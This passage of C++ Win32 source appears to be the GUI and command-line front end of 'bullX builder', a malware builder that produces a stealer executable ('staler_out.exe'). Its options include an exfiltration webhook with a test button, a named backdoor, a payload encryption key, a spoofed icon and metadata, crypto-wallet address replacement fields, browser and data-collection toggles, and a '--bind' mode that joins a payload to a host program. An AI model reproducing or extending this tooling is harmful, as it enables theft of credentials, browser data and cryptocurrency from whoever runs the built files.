    int brow = 0, coll = 0, act = 0;
    for (int i = 0; i < kBrowserCount; ++i) if (g_browserOn[i]) ++brow;
    for (int i = 0; i < kCollectCount; ++i) if (g_collectOn[i]) ++coll;
    for (int i = 1; i <= 8; ++i) if (g_chk[i]) ++act;

    std::wstring err;
    if (build_exe(tmpl, outp, o, err)) {
        log_line(L"built " + outp.wstring());
        log_line(L"targets " + std::to_wstring(brow) + L"/6   collect " +
                 std::to_wstring(coll) + L"/5   actions " + std::to_wstring(act) + L"/8");
        redraw_log();
        const std::wstring arg = L"/select,\"" + outp.wstring() + L"\"";
        ShellExecuteW(g_hwnd, L"open", L"explorer.exe", arg.c_str(), nullptr, SW_SHOWNORMAL);
    } else {
        log_line(L"fail: " + err);
        redraw_log();
        MessageBoxW(g_hwnd, (L"build failed:\n" + err).c_str(), L"bullX", MB_OK | MB_ICONERROR);
    }
}

// ---------------------------------------------------------------- window

void create_children(HWND hwnd) {
    const int col1 = kContentX + kColW + kColGap;
    const int wide = kContentW - 170;   // field width that leaves room for a button
    const int bx = kContentX + kContentW - 160;

    // Setting
    track(0, g_editWebhook = make_edit(hwnd, 101, kContentX, 166, wide, kFieldH, 2048,
                                        L"Enter your webhook here"));
    track(0, make_button(hwnd, 201, L"Send Test", bx, 166, 160, kFieldH));
    track(0, g_editIcon = make_edit(hwnd, 102, kContentX, 250, wide, kFieldH, MAX_PATH,
                                    L"Enter your .ico path"));
    track(0, make_button(hwnd, 202, L"Browse", bx, 250, 160, kFieldH));
    track(0, make_check(hwnd, 301, kContentX, 300, 340, 26));
    SendMessageW(g_pg[0].back(), WM_SETFONT, (WPARAM)g_fontCheck, TRUE);
    SendMessageW(g_pg[0].back(), WM_SETTEXT, 0, (LPARAM)kCheckNames[0]);
    track(0, g_editBackdoor = make_edit(hwnd, 103, kContentX, 382, kColW, kFieldH, 256,
                                        L"backdoor name"));
    track(0, g_editKey = make_edit(hwnd, 104, col1, 382, kColW, kFieldH, 64,
                                   L"64 hex - optional, blank = zeros"));
    for (int i = 0; i < kMetaCount; ++i) {
        const int cx = (i / 4 == 0) ? kContentX : col1;
        const int cy = 480 + (i % 4) * 40;
        track(0, g_editMeta[i] = make_edit(hwnd, 110 + i, cx, cy, kColW, 34, 64, kMetaCues[i]));
    }

    // Wallet
    track(1, make_check(hwnd, 310, kContentX, 132, 340, 26));
    SendMessageW(g_pg[1].back(), WM_SETFONT, (WPARAM)g_fontCheck, TRUE);
    SendMessageW(g_pg[1].back(), WM_SETTEXT, 0, (LPARAM)kCheckNames[9]);
    const wchar_t* wcues[4] = {L"BTC address", L"ETH address", L"USDT TRC20 address",
                               L"USDT ERC20 address"};
    for (int i = 0; i < 4; ++i) {
        const int cx = (i % 2 == 0) ? kContentX : col1;
        const int cy = (i < 2) ? 224 : 328;
        track(1, g_editWallet[i] = make_edit(hwnd, 120 + i, cx, cy, kColW, kFieldH, 256,
                                             wcues[i]));
    }

    // Option Of Steale
    for (int i = 0; i < kBrowserCount; ++i)
        track(2, make_toggle(hwnd, kBrowserIds[i], kBrowserNames[i], kContentX + i * 114, 166,
                             106, 32));
    // five toggles fill the content width exactly: last one lands on kContentR
    const int cwid = 132;
    const int cstep = (kContentW - cwid) / (kCollectCount - 1);
    for (int i = 0; i < kCollectCount; ++i)
        track(2, make_toggle(hwnd, kCollectIds[i], kCollectNames[i], kContentX + i * cstep, 256,
                             cwid, 32));
    for (int i = 1; i <= 8; ++i) {
        const int cx = (i <= 4) ? kContentX : col1;
        const int cy = 346 + ((i - 1) % 4) * 38;
        HWND c = make_check(hwnd, 301 + i, cx, cy, kColW, 26);
        SendMessageW(c, WM_SETFONT, (WPARAM)g_fontCheck, TRUE);
        SendMessageW(c, WM_SETTEXT, 0, (LPARAM)kCheckNames[i]);
        track(2, c);
    }

    // Build
    track(3, g_editOut = make_edit(hwnd, 130, kContentX, 166, wide, kFieldH, 256, nullptr));
    SendMessageW(g_editOut, WM_SETTEXT, 0, (LPARAM)L"staler_out.exe");
    track(3, make_button(hwnd, 203, L"BUILD", bx, 162, 160, 44));
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
        case WM_CREATE: {
            g_hwnd = hwnd;
            ui_gdiplus_start();
            ui_make_fonts();
            g_bgBrush = CreateSolidBrush(kBg);
            g_inputBrush = CreateSolidBrush(kInput);
            g_focusBrush = CreateSolidBrush(kInputOn);
            create_children(hwnd);
            show_page(0);
            SetTimer(hwnd, 2, 30, nullptr);  // hover poll, lives as long as the window
            return 0;
        }
        case WM_CTLCOLOREDIT: {
            HDC dc = (HDC)wParam;
            const bool focused = (GetFocus() == (HWND)lParam);
            SetTextColor(dc, kText);
            SetBkColor(dc, focused ? kInputOn : kInput);
            return (LRESULT)(focused ? g_focusBrush : g_inputBrush);
        }
        case WM_TIMER:
            if (wParam == 1) {
                ui_tick(hwnd);
                return 0;
            }
            if (wParam == 2) {
                poll_hover(hwnd);
                return 0;
            }
            return 0;
        case WM_ERASEBKGND:
            return 1;
        case WM_PAINT: {
            PAINTSTRUCT ps;
            HDC dc = BeginPaint(hwnd, &ps);
            HDC mem = CreateCompatibleDC(dc);
            HBITMAP bmp = CreateCompatibleBitmap(dc, W, H);
            HGDIOBJ old = SelectObject(mem, bmp);
            paint(mem);
            BitBlt(dc, 0, 0, W, H, mem, 0, 0, SRCCOPY);
            SelectObject(mem, old);
            DeleteObject(bmp);
            DeleteDC(mem);
            EndPaint(hwnd, &ps);
            return 0;
        }
        case WM_DRAWITEM:
            draw_item((const DRAWITEMSTRUCT*)lParam);
            return TRUE;
        case WM_COMMAND: {
            const int id = LOWORD(wParam);
            if (HIWORD(wParam) != BN_CLICKED) return 0;
            if (id == 201) { send_test(); return 0; }
            if (id == 202) { pick_icon(); return 0; }
            if (id == 203) { do_build(); return 0; }
            if (id >= 301 && id <= 310) {
                g_chk[id - 301] = !g_chk[id - 301];
                InvalidateRect(GetDlgItem(hwnd, id), nullptr, FALSE);
                return 0;
            }
            for (int i = 0; i < kBrowserCount; ++i)
                if (id == kBrowserIds[i]) {
                    g_browserOn[i] = !g_browserOn[i];
                    InvalidateRect(GetDlgItem(hwnd, id), nullptr, FALSE);
                    return 0;
                }
            for (int i = 0; i < kCollectCount; ++i)
                if (id == kCollectIds[i]) {
                    g_collectOn[i] = !g_collectOn[i];
                    InvalidateRect(GetDlgItem(hwnd, id), nullptr, FALSE);
                    return 0;
                }
            return 0;
        }
        case WM_LBUTTONDOWN: {
            const int x = (short)LOWORD(lParam);
            const int y = (short)HIWORD(lParam);
            const int cy = 32;
            auto near_dot = [&](int cxr) {
                const int dx = x - cxr, dy = y - cy;
                return dx * dx + dy * dy <= 15 * 15;
            };
            if (near_dot(W - 92)) {
                ShowWindow(hwnd, SW_MINIMIZE);
                return 0;
            }
            if (near_dot(W - 52)) {
                DestroyWindow(hwnd);
                return 0;
            }
            if (x < kSide) {
                for (int i = 0; i < 5; ++i) {
                    const int top = kNavTop + i * kNavStep;
                    if (y >= top && y < top + kNavH) {
                        if (i != g_page) show_page(i);
                        return 0;
                    }
                }
            }
            break;
        }
        case WM_NCHITTEST: {
            POINT pt{(short)LOWORD(lParam), (short)HIWORD(lParam)};
            ScreenToClient(hwnd, &pt);
            const int cy = 26;
            auto in_circle = [&](int cxr) {
                const int dx = pt.x - cxr, dy = pt.y - cy;
                return dx * dx + dy * dy <= 11 * 11;
            };
            if (in_circle(W - 96) || in_circle(W - 56)) return HTCLIENT;
            if (pt.y < 56) return HTCAPTION;
            return HTCLIENT;
        }
        case WM_KEYDOWN:
            if (wParam == VK_ESCAPE) {
                DestroyWindow(hwnd);
                return 0;
            }
            break;
        case WM_DESTROY:
            KillTimer(hwnd, 1);
            KillTimer(hwnd, 2);
            g_tickId = 0;
            ui_gdiplus_stop();
            PostQuitMessage(0);
            return 0;
        default:
            break;
    }
    return DefWindowProcW(hwnd, msg, wParam, lParam);
}

} // namespace

int APIENTRY wWinMain(HINSTANCE hInst, HINSTANCE, PWSTR, int nCmdShow) {
    int argc = 0;
    PWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);

    if (argc >= 2 && std::wcscmp(argv[1], L"--bind") == 0) {
        bool ok = false;
        std::wstring err;
        if (argc >= 5) {
            auto resolve = [](const wchar_t* p) {
                fs::path f = p;
                return f.is_relative() ? module_dir() / f : f;
            };
            ok = binder::bind(resolve(argv[2]), resolve(argv[3]), resolve(argv[4]), err);
        } else {
            err = L"usage: builder --bind <host> <payload> <out>";
        }
        if (!ok) {
            // -mwindows has no console of its own; borrow the caller's so the
            // reason lands next to the command that produced it
            if (AttachConsole(ATTACH_PARENT_PROCESS)) {
                FILE* con = nullptr;
                freopen_s(&con, "CONOUT$", "w", stdout);
                std::printf("bind failed: %ls\n", err.c_str());
            }
        }
        if (argv) LocalFree(argv);
        return ok ? 0 : 1;
    }
    if (argc >= 2 && std::wcscmp(argv[1], L"--build") == 0) {
        bool ok = false;
        if (argc >= 5) {
            BuildOpts o;
            o.key_hex = argv[2];
            o.endpoint = to_utf8(argv[3]);
            fs::path out = argv[4];
            if (out.is_relative()) out = module_dir() / out;
            o.flags = kDefaultFlags;
            if (argc >= 6) o.flags = (uint16_t)std::wcstoul(argv[5], nullptr, 0);
            std::wstring err;
            ok = build_exe(module_dir() / L"staler.exe", out, o, err);
        }
        if (argv) LocalFree(argv);
        return ok ? 0 : 1;
    }
    if (argv) LocalFree(argv);

    g_inst = hInst;
    SetProcessDPIAware();

    WNDCLASSEXW wc{};
    wc.cbSize = sizeof(wc);
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInst;
    wc.hCursor = LoadCursorW(nullptr, IDC_ARROW);
    wc.hbrBackground = nullptr;
    wc.lpszClassName = L"bullXBuilder";
    if (!RegisterClassExW(&wc)) return 1;

    const int sw = GetSystemMetrics(SM_CXSCREEN);
    const int sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hwnd = CreateWindowExW(WS_EX_APPWINDOW, L"bullXBuilder", L"bullX builder",
                                WS_POPUP | WS_VISIBLE, (sw - W) / 2, (sh - H) / 2, W, H,
                                nullptr, nullptr, hInst, nullptr);
    if (!hwnd) return 1;
    ShowWindow(hwnd, nCmdShow);
    UpdateWindow(hwnd);

    MSG msg{};
    while (GetMessageW(&msg, nullptr, 0, 0) > 0) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    return (int)msg.wParam;
}
